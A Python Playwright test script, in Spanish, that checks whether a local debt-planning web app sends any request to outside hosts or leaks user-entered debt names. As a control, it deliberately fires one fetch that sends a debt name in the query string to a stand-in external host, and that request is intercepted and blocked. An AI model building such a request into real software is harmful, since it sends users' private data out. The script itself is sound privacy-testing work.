"""tiendas/guardado/pruebas/red.py · ¿sale algo del teléfono? (PLAN.md, punto 4)

Sirve app/ en un servidor local, carga los datos de ejemplo y toca botones al azar
en las cuatro pestañas, las hojas y Armá tu plan. Anota cada petición de red.
Las que van a otro sitio se cortan (no salen de verdad) y se cuentan.

Falla si:
  - sale una petición a otro sitio (otro host, wa.me, una fuente, un análisis);
  - en MODO=tienda, sale cualquier petición a /api/ (respaldo o calendario);
  - algún dato que escribió el usuario (los nombres de las deudas) aparece en una URL o en un cuerpo.
Con MODO=hoy (por omisión) /api/ se informa como «conocido» y no falla: en la v7.115
el calendario suscrito usa /api/cal/, y eso se quita en la versión de tienda.

Uso: python tiendas/guardado/pruebas/red.py   (PASOS=200 SEMILLA=7 MODO=tienda APP_DIR=carpeta)
"""
import os, sys, json, random, threading, functools, http.server, socketserver
from urllib.parse import urlparse
from playwright.sync_api import sync_playwright

RAIZ = os.path.abspath(os.path.join(os.path.dirname(__file__), '..', '..', '..'))
APP_DIR = os.environ.get('APP_DIR') or os.path.join(RAIZ, 'app')
PASOS = int(os.environ.get('PASOS', '200'))
SEMILLA = int(os.environ.get('SEMILLA', '7'))
MODO = os.environ.get('MODO', 'hoy')
CHROME = os.environ.get('CHROME') or '/opt/pw-browsers/chromium'
if not os.path.exists(CHROME): CHROME = None


class Callado(http.server.SimpleHTTPRequestHandler):
    def log_message(self, *a): pass


def servidor():
    h = functools.partial(Callado, directory=APP_DIR)
    s = socketserver.TCPServer(('127.0.0.1', 0), h)
    threading.Thread(target=s.serve_forever, daemon=True).start()
    return s


def main():
    srv = servidor(); base = f'http://127.0.0.1:{srv.server_address[1]}'
    rnd = random.Random(SEMILLA)
    pedidas, afuera, api, fugas, errores = [], [], [], [], []
    nombres = ['Tarjeta Zorzal 7781', 'Préstamo Guaria 3321']  # nombres que solo existen en este teléfono

    with sync_playwright() as p:
        b = p.chromium.launch(executable_path=CHROME)
        ctx = b.new_context(viewport={'width': 390, 'height': 844}, locale='es-CR', accept_downloads=True)

        def ruta(route):
            r = route.request; u = urlparse(r.url)
            cuerpo = r.post_data or ''
            pedidas.append({'m': r.method, 'url': r.url[:160]})
            for nm in nombres:
                if nm in r.url or nm in cuerpo or nm.replace(' ', '%20') in r.url:
                    fugas.append({'url': r.url[:160], 'nombre': nm})
            if u.scheme in ('data', 'blob', 'about'):
                return route.continue_()
            if f'{u.scheme}://{u.netloc}' != base:
                afuera.append(r.url[:160]); return route.abort()
            if u.path.startswith('/api/'):
                api.append({'m': r.method, 'path': u.path[:80]}); return route.abort()
            return route.continue_()

        ctx.route('**/*', ruta)
        pg = ctx.new_page()
        pg.on('pageerror', lambda e: errores.append(str(e)[:200]))
        pg.on('popup', lambda w: (afuera.append('popup:' + (w.url or '')[:160]), w.close()))
        pg.on('dialog', lambda d: d.dismiss())
        pg.goto(base + '/index.html'); pg.wait_for_timeout(800)
        pg.evaluate("""(n)=>{S=sample();S.onboarded=true;S.lang='es';
            if(S.debts[0])S.debts[0].name=n[0]; if(S.debts[1])S.debts[1].name=n[1]; save(true);}""", nombres)
        pg.reload(); pg.wait_for_timeout(800)

        toques = 0
        for i in range(PASOS):
            els = pg.evaluate("""()=>{const v=[...document.querySelectorAll('[data-action],button,a[href]')].filter(e=>{
                const r=e.getBoundingClientRect(); if(r.width<4||r.height<4||r.bottom<0||r.top>innerHeight)return false;
                const c=document.elementFromPoint(r.left+r.width/2,r.top+r.height/2); return c&&(c===e||e.contains(c));});
                return v.map(e=>{const r=e.getBoundingClientRect();return [r.left+r.width/2,r.top+r.height/2];});}""")
            if not els:
                pg.keyboard.press('Escape'); pg.wait_for_timeout(150); continue
            x, y = els[rnd.randrange(len(els))]
            pg.mouse.click(x, y); toques += 1  # un toque de verdad en el centro, como un dedo
            pg.wait_for_timeout(rnd.choice([60, 120, 250]))
            if rnd.random() < 0.05:
                pg.go_back(); pg.wait_for_timeout(150)
            if pg.url.split('#')[0] != base + '/index.html':
                pg.goto(base + '/index.html'); pg.wait_for_timeout(500)
            if i % 50 == 49:  # que no se quede para siempre en la bienvenida después de «Borrar todo»
                pg.evaluate("""(n)=>{if(!S.onboarded){S=sample();S.onboarded=true;S.debts[0].name=n[0];save(true);location.reload();}}""", nombres)
                pg.wait_for_timeout(600)
        # control: la prueba tiene que poder fallar. Se manda a propósito una petición afuera con un nombre
        # y otra a /api/cal/; tienen que quedar anotadas. Después se sacan de la cuenta.
        n0, f0, a0 = len(afuera), len(fugas), len(api)
        pg.evaluate("(n)=>{try{fetch('https://ejemplo.invalid/x?d='+encodeURIComponent(n)).catch(()=>{})}catch(e){};try{fetch('/api/cal/control',{method:'POST',body:n}).catch(()=>{})}catch(e){}}", nombres[0])
        pg.wait_for_timeout(600)
        control = len(afuera) == n0 + 1 and len(fugas) >= f0 + 2 and len(api) == a0 + 1
        del afuera[n0:]; del fugas[f0:]; del api[a0:]
        b.close()
    srv.shutdown()

    fallas = []
    if afuera: fallas.append(f'{len(afuera)} peticiones a otro sitio')
    if fugas: fallas.append(f'{len(fugas)} peticiones con nombres de deudas')
    if MODO == 'tienda' and api: fallas.append(f'{len(api)} peticiones a /api/ (en la tienda no puede haber)')
    if errores: fallas.append(f'{len(errores)} errores de la página')
    if not control: fallas.append('el control no se detectó: la prueba no ve lo que sale')
    casos = 5 if MODO == 'tienda' else 4
    pasan = casos - len(fallas)
    print(json.dumps({'control_detectado': control, 'modo': MODO, 'semilla': SEMILLA, 'pasos': PASOS, 'toques': toques, 'peticiones': len(pedidas),
                      'a_otro_sitio': afuera[:20], 'api': api[:20], 'con_nombres': fugas[:10], 'errores': errores[:10],
                      'rutas_locales': len({urlparse(x['url']).path for x in pedidas if x['url'].startswith(base)})},
                     ensure_ascii=False, indent=1))
    print(f'RESULTADO: {pasan} de {casos}' + ('' if not fallas else ' · ' + '; '.join(fallas)))
    sys.exit(1 if fallas else 0)


if __name__ == '__main__':
    main()
